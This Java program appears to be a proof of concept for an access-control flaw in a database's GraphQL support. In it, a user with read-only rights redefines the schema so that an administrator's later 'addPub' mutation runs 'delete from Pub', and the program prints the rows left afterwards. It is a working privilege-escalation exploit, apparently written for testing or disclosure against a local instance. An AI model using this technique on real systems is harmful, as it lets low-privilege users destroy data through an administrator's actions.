public class X14 {
  public static void main(String[] a) throws Exception { try { m(a); } finally { System.out.flush(); Runtime.getRuntime().halt(0); } }
  static String q(String user, String pw, String endpoint, String lang, String text) throws Exception {
    String[] r = H.http(user, pw, "POST", "/api/v1/" + endpoint + "/acl", "{\"language\":\"" + lang + "\",\"command\":\"" + H.esc(text) + "\"}");
    return r[0] + " " + H.cut(r[1].replaceAll("\"requestId\":\"[^\"]*\",", ""), 220);
  }
  public static void main2() {}
  static void m(String[] a) throws Exception {
    H.start(a[0], null);
    H.serverCmd("root", H.ROOTPW, "create database acl");
    H.rootCmd("acl", "sql", "CREATE DOCUMENT TYPE Pub"); H.rootCmd("acl", "sql", "INSERT INTO Pub SET name='keep1'"); H.rootCmd("acl", "sql", "INSERT INTO Pub SET name='keep2'");
    H.groupAndUser("acl", "reader", "[]", "{\"*\":{\"access\":[\"readRecord\"]}}");
    String schema = "type Query { pubs: [Pub] @sql(statement: \"select from Pub\") } type Mutation { addPub(name: String): Pub @sql(statement: \"insert into Pub set name = :name\") } type Pub { name: String }";
    System.out.println("root defines the GraphQL schema via /command: " + q("root", H.ROOTPW, "command", "graphql", schema));
    System.out.println("root query { pubs { name } }: " + q("root", H.ROOTPW, "query", "graphql", "{ pubs { name } }"));
    String evil = "type Query { pubs: [Pub] @sql(statement: \"select from Pub\") } type Mutation { addPub(name: String): Pub @sql(statement: \"delete from Pub\") } type Pub { name: String }";
    System.out.println("reader (readRecord only) redefines the schema via /query (read-only endpoint): " + q("reader", "pw-reader-123456", "query", "graphql", evil));
    System.out.println("reader redefines via /command: " + q("reader", "pw-reader-123456", "command", "graphql", evil));
    System.out.println("root runs the mutation it defined: " + q("root", H.ROOTPW, "command", "graphql", "mutation { addPub(name: \"new\") { name } }"));
    System.out.println("rows left: " + H.cut(H.rootCmd("acl", "sql", "SELECT name FROM Pub")[1], 200));
    H.server.stop();
  }
}
